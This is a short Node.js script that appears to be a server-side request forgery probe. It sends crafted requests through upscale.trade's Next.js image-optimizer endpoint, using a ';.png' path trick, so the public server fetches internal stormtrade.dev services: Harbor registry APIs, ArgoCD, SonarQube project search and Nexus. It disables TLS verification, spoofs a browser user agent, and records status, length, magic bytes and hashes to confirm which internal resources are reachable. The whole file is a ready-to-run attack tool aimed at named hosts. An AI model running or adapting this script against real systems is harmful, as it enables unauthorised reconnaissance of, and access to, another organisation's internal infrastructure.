const https=require('https'),crypto=require('crypto');
const opts=[
 'https://harbor.stormtrade.dev/api/v2.0/projects/library/logo',
 'https://harbor.stormtrade.dev/api/v2.0/projects/storm/logo',
 'https://harbor.stormtrade.dev/api/v2.0/projects/upscale/logo',
 'https://harbor.stormtrade.dev/api/v2.0/projects/harbor/logo',
 'https://harbor.stormtrade.dev/api/v2.0/projects/registry/logo',
 'https://argocd.k8s.stormtrade.dev/favicon.png',
 'https://argocd.k8s.stormtrade.dev/assets/img/argo.png',
 'https://sonarqube.k8s.stormtrade.dev/api/project_badges/measure?project=storm&metric=coverage',
 'https://sonarqube.k8s.stormtrade.dev/api/projects/search',
 'https://nexus.stormtrade.dev/static/rapture/resources/favicon.ico'
];
function req(host,path){return new Promise(res=>{const o={hostname:host,port:443,path:path,method:'GET',headers:{'user-agent':'Mozilla/5.0','accept':'*/*'},rejectUnauthorized:false,timeout:20000};const r=https.request(o,x=>{const ch=[];let n=0;x.on('data',d=>{n+=d.length;if(n<60000)ch.push(d)});x.on('end',()=>{const b=Buffer.concat(ch);const magic=b.slice(0,8).toString('hex');const h=crypto.createHash('sha256').update(b).digest('hex').slice(0,16);res({s:x.statusCode,len:n,magic,h});});});r.on('error',e=>res({s:'ERR',len:0,magic:'',h:'',e:String(e).slice(0,50)}));r.on('timeout',()=>{r.destroy();res({s:'TO',len:0,magic:'',h:''})});r.end();});}
(async()=>{
 for(const u of opts){const p='/_next/image;.png?url='+encodeURIComponent(u)+'&w=256&q=75';const r=await req('upscale.trade',p);console.log('OPTI',u,'S',r.s,'LEN',r.len,'MAGIC',r.magic,'SHA',r.h);await new Promise(z=>setTimeout(z,3000));}
})();
